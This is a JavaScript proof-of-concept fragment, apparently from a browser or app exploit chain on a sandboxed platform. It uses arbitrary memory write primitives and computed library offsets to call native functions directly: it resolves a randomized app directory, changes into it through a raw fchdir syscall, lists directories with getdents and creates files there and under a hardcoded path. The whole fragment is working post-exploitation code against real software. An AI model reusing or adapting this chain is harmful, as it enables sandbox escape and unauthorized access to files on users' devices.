// fchdir(appdir_fd) via raw syscall, then relative opens.
// Also try the stable-looking hardcoded dir name RY4BD8rpuW.
function poc_run() {
  const lkbase = Number(native_context.targets.errno_fn) - OFFSETS.lk_errno;
  const S = (rva) => lkbase + rva;
  const wrap = native_context.targets.syscall_wrapper;
  const str = (s) => {
    const p = malloc(s.length + 1);
    for (let i = 0; i < s.length; i++) write8(p + i, s.charCodeAt(i) & 0xff);
    write8(p + s.length, 0);
    return p;
  };
  const pbuf = malloc(0x100); for (let i = 0; i < 0x100; i++) write8(pbuf + i, 0);
  const plen = malloc(8); write64(plen, 0x100);
  const d0 = malloc(0x1000), d1 = malloc(0x1000);

  const rndpath = S(0x1c200), open = S(0x1bed0), getdents = S(0x1d550);
  const windows = (tag, addr) => {
    const out = [];
    for (let i = 0; i < 8; i++) out.push({ tag: tag + '_' + i, addr: addr + i * 64, length: 64 });
    return out;
  };
  globalThis.PROBE_OUTPUTS = [
    { tag: 'path', addr: pbuf, length: 64 },
    ...windows('common', d0),
    ...windows('hard', d1),
  ];

  return [
    { address: rndpath, args: [0, pbuf, plen], tag: 'randomized_path' },
    { address: open, args: [pbuf, 0, 0], tag: 'open_appdir' },
    { rax: 13, address: wrap, args: [5], tag: 'fchdir' },
    { address: open, args: [str('common'), 0, 0], tag: 'o_common' },
    { address: getdents, args: [8, d0, 0x1000], tag: 'gd_common' },
    { address: open, args: [str('common/glbrk59.bin'), 0x602, 0x180], tag: 'create_common' },
    { address: open, args: [str('glbrk59.bin'), 0x602, 0x180], tag: 'create_appdir' },
    { address: open, args: [str('/RY4BD8rpuW/common/glbrk59b.bin'), 0x602, 0x180], tag: 'create_hard' },
    { address: open, args: [str('/RY4BD8rpuW/common'), 0, 0], tag: 'o_hard_common' },
    { address: getdents, args: [12, d1, 0x1000], tag: 'gd_hard_common' },
  ];
}
